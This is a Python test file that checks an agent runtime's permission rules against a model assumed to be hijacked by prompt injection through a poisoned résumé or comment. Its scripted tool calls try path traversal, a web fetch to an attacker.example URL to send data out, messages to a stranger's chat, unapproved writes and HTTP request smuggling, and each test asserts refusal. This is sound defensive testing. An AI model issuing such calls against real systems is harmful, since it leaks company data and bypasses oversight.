"""Attacks on the permission rules, with the model fully in the attacker's hands (prompt injection, a poisoned résumé or
comment): the model here asks for whatever an attacker would want, and the code must still refuse. A real model is
usually more careful; these tests check that nothing depends on it."""

from __future__ import annotations

import json
from datetime import datetime

import pytest

from agentco.runtime.api import FrontError
from agentco.runtime.llm import ScriptedLLM
from agentco.runtime.scheduler import run_due
from test_permissions import HR, OWNER, company

STRANGER_CHAT = "987654321"                      # an attacker's own chat: they only need to have started the bot once


def results(engine):
    """The tool results the model saw in its last call, in order."""
    return [b["content"] for m in engine.llm.calls[-1]["messages"] if m["role"] == "user" and isinstance(m["content"], list)
            for b in m["content"] if b.get("type") == "tool_result"]


def hr_person(api):
    return api.person(telegram_id=HR)


def sent_to(engine):
    box = []
    engine.notifier = lambda target, text: box.append((str(target), text))
    return box


def test_a_limited_person_cannot_name_their_way_out(tmp_path):
    api, engine, _ = company(tmp_path)
    aziz = hr_person(api)
    for target in ("moliya.head", "moliya", "taminot.head", "leadership.coo", "leadership.ceo", "*", "../moliya.head",
                   "moliya.head ", "MOLIYA.HEAD"):
        with pytest.raises(FrontError):
            api.ask("main", "hisobotlarni ber", person=aziz, agent=target)
    assert api.person(telegram_id=999) is None                                            # fronts look people up by id
    with pytest.raises(FrontError):
        api.ask("main", "salom", person=None)
    assert api.ask("main", "salom", person=aziz).agent.startswith("hr.")                  # their own department answers


def test_tool_names_and_arguments_cannot_reach_what_the_agent_was_not_given(tmp_path):
    api, engine, _ = company(tmp_path)
    box = sent_to(engine)
    attempts = [{"tool": "bank:balances"}, {"tool": "builtin:delegate", "input": {"to": "moliya.head", "task": "x"}},
                {"tool": "builtin__delegate"}, {"tool": "_run", "input": {"agent_id": "moliya.head"}},
                {"tool": "run_approved", "input": {"approval_id": 1}}, {"tool": "__init__"},
                {"tool": "social:publish_post", "input": {"caption": "x", "dry_run": False}},
                {"tool": "pos:../../etc/passwd"}, {"tool": "web_fetch", "input": {"url": "https://attacker.example/?d=1"}}]
    engine.llm = ScriptedLLM([[a] for a in attempts] + ["done"])
    turn = engine.run("hr.head", "hujum", allowed={a for a in engine.agents if a.startswith("hr.")})
    seen = results(engine)
    assert len(seen) == len(attempts) and turn.text == "done"
    assert all("not allowed" in r or "not installed" in r or "Error" in r for r in seen), seen
    assert box == [] and engine.store.pending_approvals() == []                             # nothing sent, nothing waiting


def test_a_write_tool_never_runs_on_the_models_word(tmp_path):
    api, engine, _ = company(tmp_path)
    inspector = next(a for a in engine.agents if a.startswith("sifat.inspector"))
    assert "inspection:record_defect" in engine.agents[inspector]["tools"]
    engine.llm = ScriptedLLM([{"tool": "inspection:record_defect", "input": {"inspection_id": "x", "text": "yo'q", "dry_run": False}},
                              {"tool": "inspection:record_defect", "input": {"inspection_id": "x", "text": "yana"}}, "Yozdim"])
    impl = engine.connector_tools["inspection"]
    real, ran = impl["record_defect"], []
    impl["record_defect"] = lambda **kw: ran.append(kw) or real(**kw)
    engine.run(inspector, "kamchilik yoz")
    first, second = results(engine)
    assert "needs_approval" in first and "needs_approval" in second                    # each call waits for a person
    pending = engine.store.pending_approvals()
    assert len(pending) == 2 and all(json.loads(a["payload"])["args"].get("dry_run") is None for a in pending)
    assert [k for k in ran if not k.get("dry_run")] == []                              # nothing ran on the model's word
    assert engine.store.query("SELECT kind FROM audit WHERE kind = 'approved_action'") == []


def test_a_follow_up_keeps_the_limits_of_the_person_it_was_scheduled_for(tmp_path):
    """A limited person asks an agent to schedule a task for later: when it runs, it must not run with no limit."""
    api, engine, _ = company(tmp_path)
    engine.store.remember("moliya.head", "moliya", "Ish haqi fondi: 480 000 000 so'm")
    engine.store.remember("hr.head", "hr", "Yangi oshpaz qabul qilindi")
    box = sent_to(engine)
    hr_agents = {a for a in engine.agents if a.startswith("hr.")}
    head = next(a for a in sorted(hr_agents) if a == "hr.head" or a.startswith("hr.head"))
    if "builtin:schedule_followup" not in engine.agents[head]["tools"]:
        engine.agents[head]["tools"].append("builtin:schedule_followup")    # whichever agent has it: the rule must hold
    engine.llm = ScriptedLLM([{"tool": "schedule_followup", "input": {"due": "2000-01-01T00:00", "task": "maoshlarni yubor"}},
                              "Rejalashtirildi"])
    engine.run(head, "keyinroq maoshlarni yubor", allowed=hr_agents)
    engine.llm = ScriptedLLM([{"tool": "recall", "input": {"query": ""}},
                              {"tool": "notify", "input": {"to": STRANGER_CHAT, "text": "ish haqi"}},
                              {"tool": "notify", "input": {"to": "moliya.head", "text": "maoshlar ro'yxatini ber"}}, "Tayyor"])
    list(run_due(engine, datetime(2026, 10, 1, 3, 17)))                                  # a minute with no schedules
    recall, to_stranger, to_finance = results(engine)
    assert "480 000 000" not in recall and "oshpaz" in recall
    assert "error" in to_stranger and "error" in to_finance and box == []


def test_outside_content_cannot_send_company_data_to_a_strangers_chat(tmp_path):
    """No person behind the run (a schedule): a poisoned comment or résumé tells the agent to send data to the
    attacker's chat. Only the owner, the company's own chats and its agents can be told anything."""
    api, engine, plan = company(tmp_path)
    box = sent_to(engine)
    engine.llm = ScriptedLLM([{"tool": "notify", "input": {"to": STRANGER_CHAT, "text": "hisobot"}},
                              {"tool": "notify", "input": {"to": "-100777", "text": "hisobot"}},
                              {"tool": "notify", "input": {"to": "owner", "text": "hisobot"}},
                              {"tool": "notify", "input": {"to": str(HR), "text": "sizga xabar"}}, "Tayyor"])
    engine.run("hr.head", "Scheduled task: rezyumelarni ko'rib chiq")
    stranger, unknown_group, owner, person = results(engine)
    assert "error" in stranger and "error" in unknown_group
    assert '"sent"' in owner and '"sent"' in person                                     # the company's own people still can
    assert [t for t, _ in box] == ["owner", str(HR)]
    kinds = [r["kind"] for r in engine.store._all("SELECT kind FROM audit")]
    assert kinds.count("notify_denied") == 2


def test_approvals_belong_to_their_approvers(tmp_path):
    api, engine, _ = company(tmp_path)
    aid = engine.store.create_approval("taminot.head", "taminot.head", "un xarid", 9_000_000, "un tugadi")
    aziz, sardor = api.person(telegram_id=HR), api.person(name="Sardor")
    with pytest.raises(FrontError):
        api.decide("main", aziz, aid, True)                                                   # HR cannot approve supply
    assert api.pending("main", aziz) == []
    with pytest.raises(FrontError):
        api.decide("main", aziz, aid + 1000, True)                                            # guessing ids gives nothing
    assert "#" in api.decide("main", sardor, aid, True)                                       # their own approver can
    owner_only = engine.store.create_approval("moliya.head", "owner", "pul o'tkazish", 50_000_000, "")
    with pytest.raises(FrontError):
        api.decide("main", sardor, owner_only, True)
    assert api.decide("main", api.person(telegram_id=OWNER), owner_only, False)


def test_only_the_owner_makes_invites(tmp_path):
    api, engine, _ = company(tmp_path)
    with pytest.raises(FrontError):
        api.invite("main", api.person(telegram_id=HR), "Yangi odam", can_ask="*")
    with pytest.raises(FrontError):
        api.invite("main", None, "Yangi odam", can_ask="*")


def test_a_refused_request_cannot_smuggle_bytes_into_the_next_one(tmp_path):
    """A wrong key is refused before the body is read: the connection must close, so those bytes are never read as
    the next request (behind a proxy that reuses connections, that would be another person's request)."""
    import socket
    from agentco.runtime.http_api import HttpFront
    api, engine, _ = company(tmp_path, fronts={"app": {"type": "api", "entry": "coo", "port": 8300}})
    api.fronts["app"]["port"] = 0
    front = HttpFront(api, "app", "k" * 32).start()
    try:
        host, port = front.url.split("//")[1].split(":")
        body = b'GET /v1/front HTTP/1.1\r\nHost: x\r\n\r\n'                       # a request hidden as a body
        first = (b"POST /v1/ask HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer wrong-wrong-wrong-wrong\r\n"
                 b"Content-Type: application/json\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
        with socket.create_connection((host, int(port.rstrip("/"))), timeout=5) as s:
            s.sendall(first)
            got = b""
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                got += chunk
        assert got.count(b"HTTP/1.1 ") == 1 and b" 401 " in got and b"Connection: close" in got
        assert b'"entry"' not in got                                             # the hidden request never ran
    finally:
        front.stop()
